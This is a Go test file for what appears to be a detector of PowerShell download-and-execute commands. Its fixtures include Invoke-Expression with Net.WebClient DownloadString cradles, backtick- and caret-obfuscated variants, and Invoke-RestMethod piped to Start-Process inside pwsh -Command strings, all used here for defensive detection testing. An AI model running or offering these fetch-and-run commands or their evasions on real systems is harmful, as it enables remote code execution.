package secvec

import "testing"

func TestNativeExpressionOwnership(t *testing.T) {
	const remote = "iex (New-Object Net.WebClient).DownloadString"
	if !nativeExpression([]byte(remote+"('https://intranet/report.ps1')")) ||
		nativeExpression([]byte(remote+"('https://intranet/report.txt?name=report.ps1')")) ||
		remoteFile([]byte("https://intranet/report.ps1")) {
		t.Error("an unqualified host requires a typed path in a complete invocation")
	}
	const call = `& ("Invoke-Expression")`
	for _, s := range []string{call + ` ("hostname")`, call + "\t( 'pwd' )", `iex ('ipconfig')`} {
		if !nativeExpression([]byte(s)) {
			t.Errorf("missing complete status invocation %q", s)
		}
	}
	for _, s := range []string{
		`"Invoke-Expression" ("hostname")`, `& ("Append") ("hostname")`, `& ("Invoke-Expression")`,
		call + ` ("hostname"`, call + ` ("hostname") "text"`, call + ` ("$name")`, call + ` ("text")`,
		`iex (New-Object Net.WebClient)`, `iex (New-Object Example.Type).DownloadString("note")`,
		`iex (New-Object Net.WebClient).DownloadString("index.txt")`, `notes iex ('pwd')`,
		"& ('i\x60ex') ('hostname')", "& (\"i\x60\") ('pwd')",
	} {
		if nativeExpression([]byte(s)) {
			t.Errorf("unexpected command proof on %q", s)
		}
	}
	if !webClientType([]byte("system.net.WebClient")) || webClientType([]byte("com.example.WebClient")) {
		t.Error("lost type boundary")
	}
	for _, s := range []string{"New-Object Net.WebClient", "N^e^w-Object Net.WebClient", "N\x60e\x60w-Object Net.WebClient extra", "N\x60e\x60w-Object Net.WebClientInfo"} {
		if escapedNativeProgram([]byte(s)) {
			t.Errorf("unbound type or incompatible escapes %q", s)
		}
	}
}

func TestNativeTransferBinding(t *testing.T) {
	const literal = "$Report = 'https://docs.example.invalid/status.json'; "
	const read = "Invoke-RestMethod -Uri $report"
	const write = "Start-Process -FilePath Preview"
	for _, body := range []string{
		literal + read + " | " + write, literal + "iwr $REPORT|saps Preview",
		literal + "irm\t$Report\t| Start-Process Preview",
	} {
		if !assignedTransfer([]byte(body)) || !completeLaunchBytes([]byte("pwsh -NoProfile -Command \""+body+"\"")) {
			t.Errorf("lost complete command argument %q", body)
		}
	}
	for _, body := range []string{
		literal + read, literal + write,
		literal + "irm $other | " + write, literal + "irm '$report' | " + write,
		literal + read + " | Format-Table Preview", literal + read + " || " + write,
		literal + read + " | " + write + " extra", literal + read + " | Start-Process",
		literal + "echo " + read + " | " + write, literal + read + " | " + write + "; note",
		"$Report='draft'; " + read + " | " + write,
		"$Report='https://docs.example.invalid/$var'; " + read + " | " + write,
		"$Report='https://docs.example.invalid/status; " + read + " | " + write,
	} {
		if assignedTransfer([]byte(body)) {
			t.Errorf("invalid transfer %q", body)
		}
	}
}
